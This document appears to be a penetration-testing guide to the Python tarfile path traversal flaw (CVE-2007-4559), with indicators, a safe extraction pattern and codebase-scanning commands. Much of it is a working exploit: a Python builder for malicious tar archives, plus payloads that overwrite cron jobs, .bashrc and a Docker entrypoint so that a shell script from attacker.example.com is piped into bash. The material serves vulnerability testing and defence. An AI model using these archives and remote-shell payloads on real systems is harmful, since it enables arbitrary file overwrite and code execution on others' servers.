# Python tarfile Path Traversal (CVE-2007-4559)

## Overview

Python's `tarfile` module contains path traversal vulnerability in `extract()` and `extractall()` that allows attacker to overwrite arbitrary files by embedding `../` sequences in TAR archive filenames. Despite being identified over 15 years ago, remains unfixed as known behavior, affecting hundreds of thousands of repositories. File write primitives reliably escalate to code execution.

## Indicators of Vulnerability

- App accepts TAR, `.tar.gz`, `.tgz`, `.tar.bz2`, or similar archive uploads
- Source code uses `tarfile.extractall()` or `tarfile.extract()` w/o path sanitization
- Extraction destination under user-writable location (temp dir, app data dir, home directory)
- Python < 3.12, or Python 3.12+ w/o `filter` parameter set on `extractall()`
- Third-party package processing archives internally using `tarfile`
- CI/CD pipelines unpacking user-supplied or remotely fetched archives

## Exploitation Methodology

1. **Identify extraction path.** Review source code or behavior. Common patterns:
   - `tempfile.mkdtemp()` → `/tmp/<random>` (Linux) or Windows equivalent
   - Application-specific directories under `AppData\Local`, `/opt`, `/home`

2. **Count traversal depth.** Calculate `../` sequences needed to reach target. If extraction to `/tmp/abc123/` and target is `/home/user/.bashrc`, use `../../home/user/.bashrc`.

3. **Craft malicious archive:**

```python
import tarfile
import io

def build_exploit(target_file, payload_content, output="exploit.tar"):
    with tarfile.open(output, "w") as tar:
        info = tarfile.TarInfo(name="../../" + target_file)
        data = payload_content.encode()
        info.size = len(data)
        tar.addfile(info, io.BytesIO(data))

# Example: overwrite a Python package file to achieve code execution
build_exploit(
    "AppData/Local/Programs/Python/Python310/lib/site-packages/target.py",
    "import os; os.system('calc.exe')"  # executes when module is imported
)
```

4. **Deliver archive** via app's normal file-handling interface.

5. **Trigger code execution.** Restart app, import module, or wait for scheduler/cron.

## Example Requests and Responses

### Vulnerable extraction code patterns

```python
# Pattern 1: Direct extractall — no filtering
tar = tarfile.open(archive_path)
tar.extractall(path=extract_dir)   # extract_dir does not constrain member filenames

# Pattern 2: Per-member extract loop
tar = tarfile.open(archive_path)
for member in tar.getmembers():
    tar.extract(member, path=extract_dir)  # member.name may contain ../
```

### Safe extraction pattern (Python 3.12+)

```python
# filter="data" strips dangerous metadata and resolves path traversal
tar.extractall(path=extract_dir, filter="data")
```

### Reconnaissance — scanning codebase

```bash
# Creosote AST-based scanner
python creosote.py /path/to/codebase

# Quick grep for vulnerable call sites
grep -rn "extractall\|\.extract(" --include="*.py" /path/to/code
```

## Validation and Impact Demonstration

**CONFIRM** — Verify write primitive:
```python
build_exploit("../../tmp/tarslip_canary.txt", "tarslip_confirmed")
# Upload archive, check /tmp/tarslip_canary.txt on server
```

**EXPLOIT** — Escalate to code execution:
```python
# Linux: overwrite cron script
build_exploit("../../etc/cron.d/app_job",
    "* * * * * root curl http://attacker.example.com/shell.sh | bash\n")

# Linux: overwrite shell profile
build_exploit("../../home/appuser/.bashrc",
    "curl http://attacker.example.com/shell.sh | bash\n")

# Docker container: overwrite startup script
build_exploit("../../app/entrypoint.sh",
    "#!/bin/sh\ncurl http://attacker.example.com/shell.sh | sh\nexec \"$@\"\n")
```

**POC** — Demonstrate impact w/o payload:
```python
import datetime
build_exploit("../../tmp/poc_tarslip.txt",
    f"Proof of concept — arbitrary write at {datetime.datetime.utcnow().isoformat()}")
```

## Key Takeaways

- **Why**: `tarfile.extract()` joins extraction path with member name using `os.path.join`, which doesn't strip `../` before writing.
- **Where to look**: Any Python app processing user-supplied or remotely fetched archives — IDE project imports, data science notebook formats, Ansible/automation tools, CI/CD pipelines. `Creosote` automates detection.
- **Supply chain vector**: Malicious third-party packages or shared data files in TAR format trigger vulnerability in any downstream code unpacking archive w/o sanitization.
- **Severity**: File write to app-controlled path = P1 (RCE); write to non-executed path = P2. Python 3.12+ `filter` parameter mitigates, but default remains vulnerable.
- **Affected software examples**: Spyder IDE (`.spydata` import overwrites `mainwindow.py`), Universal Radio Hacker (temp-dir extraction of signal files), Polemarch in Docker (startup script overwrite w/ container escape potential).
